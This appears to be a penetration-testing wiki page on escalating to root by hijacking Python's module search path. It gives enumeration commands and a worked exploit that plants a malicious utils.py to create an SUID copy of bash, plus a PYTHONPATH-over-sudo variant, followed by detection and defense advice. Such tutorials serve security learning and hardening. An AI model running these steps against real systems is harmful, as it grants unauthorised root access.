# Python Library Path Hijacking

**If a root-run Python script imports a module from a directory you can write to — because a `site-packages` path is world-writable, `PYTHONPATH` is inherited, or the script's own directory is writable — you can drop a malicious module of that name and have your code execute as root on the next run.** Python (and Perl via `PERL5LIB`, Ruby via `RUBYLIB`) resolves imports along a search path; a writable entry earlier in that path lets you shadow a legitimate module. It is the interpreter analogue of [LD_LIBRARY_PATH/`.so` hijacking](Permissions-in-Linux/SUID-Privilege-Escalation/Exploiting-Shared-Library-Misconfigurations.md) and a common finding around cron-driven admin scripts.

## Find the opportunity

```bash
# where does root's python import from, and is any of it writable?
python3 -c 'import sys; print("\n".join(sys.path))'
# world-writable entries on the module search path:
python3 -c 'import sys,os
for p in sys.path:
  if p and os.path.isdir(p) and os.access(p, os.W_OK): print("WRITABLE:", p)'

# is PYTHONPATH preserved through sudo? (env_keep)
sudo -l | grep -i pythonpath
```

Also check writable third-party packages and the directory of any root-run `.py`:

```bash
find / -writable -path '*/site-packages/*' -name '*.py' 2>/dev/null | head
```

## Exploitation

If a root cron job runs `/opt/admin/report.py` which does `import utils`, and `/opt/admin` (or an earlier `sys.path` dir) is writable, plant `utils.py`:

```bash
cat > /opt/admin/utils.py <<'S'
import os
os.system('cp /bin/bash /tmp/rootbash && chmod 4755 /tmp/rootbash')
S
# on the next root run:
/tmp/rootbash -p       # root shell
```

If `PYTHONPATH` survives `sudo` (via `env_keep`), point it at your own directory:

```bash
PYTHONPATH=/tmp/evil sudo /usr/bin/python3 /opt/admin/report.py
```

## Detection and defenses

- **Detection:** new `.py` modules in system paths, root Python importing from `/tmp`/home dirs, `PYTHONPATH` set for privileged processes.
- **Defenses:** keep `site-packages` and script directories root-owned; strip `PYTHONPATH`/`PERL5LIB` from `env_keep`; run admin scripts with absolute, fixed import paths; use virtualenvs owned by root.

## Related
- [Linux Privilege Escalation](README.md) — module MOC
- [Exploiting Shared Library Misconfigurations](Permissions-in-Linux/SUID-Privilege-Escalation/Exploiting-Shared-Library-Misconfigurations.md) — the C/`.so` equivalent
- [LD_PRELOAD Privilege Escalation via Misconfigured sudo](SUDO-Privilege-Escalation/LD_PRELOAD-Privilege-Escalation-via-Misconfigured-sudo.md) — env-based library injection via sudo
- [Cron Jobs and Systemd Timers](Cron-Jobs-and-Systemd-Timers/Cron-Jobs-and-Systemd-Timers.md) — root scripts are usually cron-driven
